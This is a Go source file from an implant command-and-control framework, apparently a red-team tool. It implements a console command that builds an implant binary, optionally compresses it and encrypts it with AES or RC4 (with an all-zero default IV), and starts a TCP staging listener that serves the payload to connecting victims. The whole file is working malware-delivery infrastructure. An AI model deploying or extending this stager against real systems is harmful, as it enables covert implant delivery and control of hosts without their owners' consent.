package jobs


import (
	"bytes"
	"compress/zlib"
	"context"
	"encoding/binary"
	"net/url"
	"strconv"
	"strings"

	"github.com/cryptdefender3232/phantom/client/command/generate"
	"github.com/cryptdefender3232/phantom/client/console"
	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/cryptdefender3232/phantom/util"
	"github.com/cryptdefender3232/phantom/util/encoders"
	"github.com/spf13/cobra"
)

func StageListenerCmd(cmd *cobra.Command, con *console.PhantomClient, args []string) {
	profileName, _ := cmd.Flags().GetString("profile")
	listenerURL, _ := cmd.Flags().GetString("url")
	aesEncryptKey, _ := cmd.Flags().GetString("aes-encrypt-key")
	aesEncryptIv, _ := cmd.Flags().GetString("aes-encrypt-iv")
	rc4EncryptKey, _ := cmd.Flags().GetString("rc4-encrypt-key")
	compressF, _ := cmd.Flags().GetString("compress")
	compress := strings.ToLower(compressF)

	if profileName == "" || listenerURL == "" {
		con.PrintErrorf("Missing required flags, see `help stage-listener` for more info\n")
		return
	}

	stagingURL, err := url.Parse(listenerURL)
	if err != nil {
		con.PrintErrorf("Listener-url format not supported")
		return
	}
	stagingPort, err := strconv.ParseUint(stagingURL.Port(), 10, 32)
	if err != nil {
		con.PrintErrorf("error parsing staging port: %v\n", err)
		return
	}

	profile := generate.GetImplantProfileByName(profileName, con)
	if profile == nil {
		con.PrintErrorf("Profile not found\n")
		return
	}

	if rc4EncryptKey != "" && aesEncryptKey != "" {
		con.PrintErrorf("Cannot use both RC4 and AES encryption\n")
		return
	}

	rc4Encrypt := false
	if rc4EncryptKey != "" {
		if len(rc4EncryptKey) < 1 || len(rc4EncryptKey) > 256 {
			con.PrintErrorf("Incorrect length of RC4 Key\n")
			return
		}
		rc4Encrypt = true
	}

	aesEncrypt := false
	if aesEncryptKey != "" {
		if len(aesEncryptKey)%16 != 0 {
			con.PrintErrorf("Incorrect length of AES Key\n")
			return
		}

		if aesEncryptIv == "" {
			aesEncryptIv = "0000000000000000"
		}

		if len(aesEncryptIv)%16 != 0 {
			con.PrintErrorf("Incorrect length of AES IV\n")
			return
		}

		aesEncrypt = true
	}

	stage2, err := generate.GetPhantomBinary(profile, con)
	if err != nil {
		con.PrintErrorf("%s\n", err)
		return
	}

	switch compress {
	case "zlib":
		var compBuff bytes.Buffer
		zlibWriter := zlib.NewWriter(&compBuff)
		zlibWriter.Write(stage2)
		zlibWriter.Close()
		stage2 = compBuff.Bytes()
	case "gzip":
		stage2, _ = encoders.GzipBuf(stage2)
	case "deflate9":
		fallthrough
	case "deflate":
		stage2 = util.DeflateBuf(stage2)
	}

	if aesEncrypt {
		stage2 = util.PreludeEncrypt(stage2, []byte(aesEncryptKey), []byte(aesEncryptIv))
	}

	if rc4Encrypt {
		stage2 = util.RC4EncryptUnsafe(stage2, []byte(rc4EncryptKey))
	}

	switch stagingURL.Scheme {
	case "tcp":
		stage2 = prependPayloadSize(stage2)
		ctrl := make(chan bool)
		con.SpinUntil("Starting TCP staging listener...", ctrl)
		stageListener, err := con.Rpc.StartTCPStagerListener(context.Background(), &clientpb.StagerListenerReq{
			Protocol: clientpb.StageProtocol_TCP,
			Data:     stage2,
			Host:     stagingURL.Hostname(),
			Port:     uint32(stagingPort),
		})
		ctrl <- true
		<-ctrl
		if err != nil {
			con.PrintErrorf("Error starting TCP staging listener: %v\n", err)
			return
		}
		con.PrintInfof("Job %d (tcp) started\n", stageListener.GetJobID())

	default:
		con.PrintErrorf("Unsupported staging protocol: %s\n", stagingURL.Scheme)
		return
	}

	if aesEncrypt {
		con.PrintInfof("AES KEY: %v\n", aesEncryptKey)
		con.PrintInfof("AES IV: %v\n", aesEncryptIv)
	}

	if rc4Encrypt {
		con.PrintInfof("RC4 KEY: %v\n", rc4EncryptKey)
	}
}

func prependPayloadSize(payload []byte) []byte {
	payloadSize := uint32(len(payload))
	lenBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(lenBuf, payloadSize)
	return append(lenBuf, payload...)
}
